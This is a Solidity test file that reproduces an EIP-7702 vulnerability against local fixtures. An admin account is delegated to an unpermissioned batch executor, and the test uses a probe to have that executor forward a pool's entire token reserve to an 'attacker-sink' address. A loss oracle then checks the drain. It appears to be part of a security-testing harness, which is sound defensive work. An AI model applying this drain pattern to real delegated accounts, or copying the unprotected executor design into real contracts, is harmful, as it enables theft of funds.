// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Deleg7702Harness} from "../../src/seven02/Deleg7702Harness.sol";
import {IProbe} from "../../src/core/IProbe.sol";
import {UnauthBatchExecProbe} from "../../src/seven02/probes/UnauthBatchExecProbe.sol";
import {TestToken} from "../../fixtures/7702/TestToken.sol";
import {QntReservePool, VulnerableBatchExecutorDelegate} from "../../fixtures/7702/QntPool7702.sol";

/// @notice Real-7702 drive of the QNT reserve-pool class: a privileged ADMIN EOA is delegated to
///         an UNPERMISSIONED batch executor. Any caller drives the admin's delegated code to call
///         a third contract (the pool) that trusts the admin by address -> the pool is drained.
contract QntPool7702Test is Deleg7702Harness {
    uint256 constant RESERVE = 1_974e18;

    function test_qnt_pool() public {
        (address admin, uint256 pk) = createAccount("qnt-admin");
        VulnerableBatchExecutorDelegate impl = new VulnerableBatchExecutorDelegate();
        delegateTo(pk, address(impl));
        assertDelegated(admin);

        TestToken token = new TestToken();
        QntReservePool pool = new QntReservePool(admin, address(token));
        token.mint(address(pool), RESERVE);

        address sink = makeAddr("attacker-sink");
        bytes memory innerData =
            abi.encodeWithSignature("forwardTransaction(address,uint256)", sink, RESERVE);

        // The probe names no victim holder; it just drives the admin's open executor. The TEST
        // declares the third-party holder (the pool) via the loss oracle's Watch list.
        UnauthBatchExecProbe probe = new UnauthBatchExecProbe(address(token), address(pool), innerData);

        IProbe[] memory probes = new IProbe[](1);
        probes[0] = probe;

        Watch memory w;
        w.tokens = new address[](1);
        w.tokens[0] = address(token);
        w.holders = new address[](1);
        w.holders[0] = address(pool);
        w.gainers = new address[](1);
        w.gainers[0] = sink;
        runBatteryWatched("qnt-pool", admin, probes, w);
    }
}
